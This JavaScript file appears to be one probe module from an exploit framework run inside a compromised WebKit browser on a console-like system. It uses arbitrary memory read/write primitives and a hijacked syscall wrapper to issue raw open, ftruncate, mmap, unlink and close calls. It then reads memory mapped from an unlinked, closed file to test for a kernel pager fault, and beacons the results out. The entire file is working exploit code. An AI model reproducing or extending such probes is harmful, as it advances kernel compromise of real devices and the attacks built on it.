// probe268 — fault the PFS pager on an unlinked/closed inode via the full
// 64-bit mapping address.
// R0: open
// R1: ftruncate 0x2000 + fill 0x42
// R2: mmap(0x2000, RW, SHARED) -> full 64-bit addr; unlink; close
// finish: read_memory(full addr, 0x20) -> the pager fault after unlink.
const P268_PATH = '/user/system/webkit/webbrowser/p268_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let P268_path = 0, P268_buf = 0;
let P268_fd = -1, P268_mmap_lo = 0, P268_mmap_hi = 0, P268_unlink = -2, P268_close = -2;

function P268_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P268_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P268_path = P268_str(P268_PATH);
  P268_buf = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(P268_buf + i, 0x42);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P268_path, 0x202, 0x1c0], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    const fdN = P268_prev(1);
    P268_fd = fdN === null ? -1 : Number(fdN);
    return [
      { rax: 480, address: t.syscall_wrapper, args: [P268_fd, 0x2000], tag: 'grow' },
      { rax: 476, address: t.syscall_wrapper, args: [P268_fd, P268_buf, 0x100, 0], tag: 'pw0' },
      { rax: 476, address: t.syscall_wrapper, args: [P268_fd, P268_buf, 0x100, 0x1000], tag: 'pw1' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fd = P268_fd;
  return [
    { rax: 477, address: t.syscall_wrapper, args: [0, 0x2000, 3, 1, fd, 0], tag: 'mmap' },
    { rax: 10, address: t.syscall_wrapper, args: [P268_path], tag: 'unlink' },
    { rax: 6, address: t.syscall_wrapper, args: [fd], tag: 'close' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 3; }
function poc_finish() {
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  const ghi = (idx) => stage_view.getUint32(0xc000 + idx * 8 + 4, true) | 0;
  P268_mmap_lo = g(1); P268_mmap_hi = ghi(1);
  P268_unlink = g(2); P268_close = g(3);
  const addr = P268_mmap_hi * 4294967296 + (P268_mmap_lo >>> 0);
  let hex = '', rerr = '';
  if (addr > 0) {
    try {
      const bytes = read_memory(addr, 0x20, 'P268_MAP');
      for (let i = 0; i < 0x20; i++) hex += ('0' + bytes[i].toString(16)).slice(-2);
    } catch (e) { rerr = String((e && e.message) || e).slice(0, 40); }
  }
  beacon('P268', `fd=${P268_fd}|mmap=0x${P268_mmap_hi.toString(16)}${('00000000' + P268_mmap_lo.toString(16)).slice(-8)}|unlink=${P268_unlink}|close=${P268_close}|map=${hex}|rerr=${rerr}`);
}
